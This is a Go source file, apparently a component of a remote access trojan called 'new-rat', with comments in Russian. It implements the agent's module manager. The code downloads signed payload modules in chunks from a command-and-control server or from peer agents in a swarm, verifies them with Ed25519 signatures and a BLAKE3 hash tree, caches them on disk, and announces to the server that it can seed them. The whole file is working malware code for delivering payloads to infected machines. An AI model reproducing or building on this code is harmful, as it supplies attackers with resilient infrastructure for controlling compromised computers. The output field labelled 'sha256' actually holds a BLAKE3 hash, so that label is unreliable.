//go:build windows

package agent

// Менеджер модулей этапа M1: качанки из роя (docs/SWARM.md), проверка подписи и
// дерева хэшей, локальный кэш для раздачи. Запуск кода модулей — M3.

import (
	"bytes"
	"crypto/ed25519"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/P0leno/new-rat/agent/internal/blake3"
	"github.com/P0leno/new-rat/agent/internal/c2"
)

// moduleInfo — что агент знает о модуле.
type moduleInfo struct {
	ID      string
	Version string
	Size    int64
	Tree    string
	Have    [][]byte // валидные чанки по индексу
	Saved   bool     // целиком скачан и проверен
	Serving bool
	LastErr string
}

type moduleMgr struct {
	mu      sync.Mutex
	mods    map[string]*moduleInfo
	dir     string
	servers []string // запасные адреса сервера (веб-сиды)
}

var modmgr = &moduleMgr{mods: map[string]*moduleInfo{}}

func modDir() string {
	if dir, err := appDataDir(); err == nil {
		return filepath.Join(dir, "mods")
	}
	return "mods"
}

func (m *moduleMgr) init(cf Config) {
	m.dir = modDir()
	m.servers = append([]string{cf.ServerURL}, cf.Servers...)
}

func (m *moduleMgr) dump() []map[string]any {
	m.mu.Lock()
	defer m.mu.Unlock()
	out := make([]map[string]any, 0, len(m.mods))
	for _, md := range m.mods {
		have := 0
		for _, ch := range md.Have {
			if ch != nil {
				have++
			}
		}
		out = append(out, map[string]any{
			"id": md.ID, "version": md.Version, "size": md.Size,
			"chunks": have, "saved": md.Saved, "serving": md.Serving, "error": md.LastErr,
		})
	}
	sort.Slice(out, func(i, j int) bool { return out[i]["id"].(string) < out[j]["id"].(string) })
	return out
}

// treeRoot — корень дерева Меркла над уже имеющимися чанками (nil-чанки пропускаются).
func treeRoot(chunks [][]byte) (string, int) {
	var level [][]byte
	for _, ch := range chunks {
		if ch != nil {
			h := blake3.Sum256(ch)
			level = append(level, h[:])
		}
	}
	n := len(level)
	if n == 0 {
		return "", 0
	}
	for len(level) > 1 {
		next := make([][]byte, 0, (len(level)+1)/2)
		for i := 0; i < len(level); i += 2 {
			r := level[i]
			if i+1 < len(level) {
				r = level[i+1]
			}
			h := blake3.Sum256(append(append([]byte{}, level[i]...), r...))
			next = append(next, h[:])
		}
		level = next
	}
	return hex.EncodeToString(level[0]), n
}

func verifyManifest(m *c2.ModuleManifest) error {
	pub, err := base64.StdEncoding.DecodeString(m.Pub)
	if err != nil || len(pub) != ed25519.PublicKeySize {
		return errors.New("manifest: bad pub")
	}
	sig, err := base64.StdEncoding.DecodeString(m.Sig)
	if err != nil {
		return errors.New("manifest: bad sig")
	}
	raw, err := json.Marshal(struct {
		ChunkSize int    `json:"chunk_size"`
		Chunks    int    `json:"chunks"`
		ModuleID  string `json:"module_id"`
		Name      string `json:"name"`
		Pub       string `json:"pub"`
		Size      int64  `json:"size"`
		TreeHash  string `json:"tree_hash"`
		Version   string `json:"version"`
	}{m.ChunkSize, m.Chunks, m.ModuleID, m.Name, m.Pub, m.Size, m.TreeHash, m.Version})
	if err != nil {
		return err
	}
	if !ed25519.Verify(pub, raw, sig) {
		return errors.New("manifest: подпись не сходится")
	}
	if len(m.Hashes) != m.Chunks {
		return errors.New("manifest: хэшей не столько же, сколько чанков")
	}
	return nil
}

// ensure скачивает модуль: чанки у сервера, при их отсутствии — у сидов-агентов.
func (m *moduleMgr) ensure(client *c2.Client, agentID, moduleID string) ([]byte, error) {
	m.mu.Lock()
	md := m.mods[moduleID]
	dir := m.dir
	servers := append([]string{}, m.servers...)
	m.mu.Unlock()
	if md != nil && md.Saved {
		return os.ReadFile(filepath.Join(dir, moduleID+".bin"))
	}

	meta, err := client.ModuleMeta(moduleID)
	if err != nil {
		return nil, err
	}
	if err := verifyManifest(&meta.Manifest); err != nil {
		return nil, err
	}
	// прежняя попытка: докачиваем только недостающее
	m.mu.Lock()
	if m.mods[moduleID] == nil {
		m.mods[moduleID] = &moduleInfo{
			ID: meta.Manifest.ModuleID, Version: meta.Manifest.Version,
			Size: meta.Manifest.Size, Tree: meta.Manifest.TreeHash,
			Have: make([][]byte, meta.Manifest.Chunks),
		}
	}
	md = m.mods[moduleID]
	m.mu.Unlock()

	for i := 0; i < meta.Manifest.Chunks; i++ {
		m.mu.Lock()
		have := md.Have[i]
		m.mu.Unlock()
		if have != nil {
			continue
		}
		want := meta.Manifest.Hashes[i]
		var data []byte
		var ferr error
		// 1) у сервера
		if meta.ServerHas {
			data, ferr = client.FetchChunk(moduleID, i)
			if ferr == nil && blake3.Hex(data) != want {
				ferr = errors.New("bad hash")
			}
		}
		// 2) у сидов
		if ferr != nil && len(meta.Peers[fmt.Sprint(i)]) > 0 {
			for range meta.Peers[fmt.Sprint(i)] {
				for _, srv := range servers {
					data, ferr = client.FetchChunkFrom(moduleID, i, strings.TrimRight(srv, "/"), "")
					if ferr == nil && blake3.Hex(data) == want {
						break
					}
				}
				if ferr == nil && blake3.Hex(data) == want {
					break
				}
			}
		}
		if ferr != nil || blake3.Hex(data) != want {
			md.LastErr = fmt.Sprintf("чанк %d: %v", i, ferr)
			return nil, errors.New(md.LastErr)
		}
		m.mu.Lock()
		md.Have[i] = data
		m.mu.Unlock()
	}

	// полная проверка дерева перед сборкой
	root, n := treeRoot(md.Have)
	if n != meta.Manifest.Chunks || root != meta.Manifest.TreeHash {
		md.LastErr = "дерево хэшей не сходится"
		return nil, errors.New(md.LastErr)
	}
	var buf bytes.Buffer
	for _, ch := range md.Have {
		buf.Write(ch)
	}
	if int64(buf.Len()) != meta.Manifest.Size {
		md.LastErr = "размер не сходится"
		return nil, errors.New(md.LastErr)
	}
	if err := os.MkdirAll(dir, 0700); err == nil {
		_ = os.WriteFile(filepath.Join(dir, moduleID+".bin"), buf.Bytes(), 0600)
	}
	md.Saved, md.Serving = true, true
	// сообщаем серверу, что держим все чанки
	go func() {
		idx := make([]int, meta.Manifest.Chunks)
		for i := range idx {
			idx[i] = i
		}
		if err := client.Announce(agentID, moduleID, idx); err != nil {
			log.Printf("announce %s: %v", moduleID, err)
		}
	}()
	return buf.Bytes(), nil
}

// fetch — задача cmd=module: {"module_id","url"?}; download — вернуть hex данных модуля.
func (m *moduleMgr) fetch(client *c2.Client, agentID string, args json.RawMessage) (map[string]any, error) {
	var req struct {
		ModuleID string `json:"module_id"`
		URL      string `json:"url"`
	}
	if err := json.Unmarshal(args, &req); err != nil || req.ModuleID == "" {
		return nil, errors.New("module: expected {module_id}")
	}
	start := time.Now()
	data, err := m.ensure(client, agentID, req.ModuleID)
	if err != nil {
		return nil, err
	}
	_ = client.Serve(agentID)
	sum := blake3.Sum256(data)
	return map[string]any{
		"module_id": req.ModuleID,
		"size":      len(data),
		"sha256":    hex.EncodeToString(sum[:]),
		"ms":        time.Since(start).Milliseconds(),
	}, nil
}
